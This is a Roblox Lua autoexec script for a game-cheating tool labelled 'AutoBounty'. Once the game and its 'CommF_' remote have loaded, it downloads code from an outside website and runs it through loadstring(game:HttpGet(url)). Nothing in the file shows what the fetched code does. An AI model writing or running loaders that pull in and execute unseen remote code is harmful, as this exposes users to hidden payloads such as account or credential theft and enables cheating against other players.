repeat
    task.wait()
until game:IsLoaded()

local LINKS = {
    "https://vxezestudio.online/api/scripts/script_ASLcEjQXbhENw/stream/init",
}

local remotes = game:GetService("ReplicatedStorage"):WaitForChild("Remotes", 30)
if remotes and remotes:FindFirstChild("CommF_") then
    task.wait(3)
    for _, url in ipairs(LINKS) do
        local ok, err = pcall(function()
            loadstring(game:HttpGet(url))()
        end)
        if ok then
            break
        end
        warn("[AutoBounty autoexec] Loi nap " .. url .. ": " .. tostring(err))
    end
end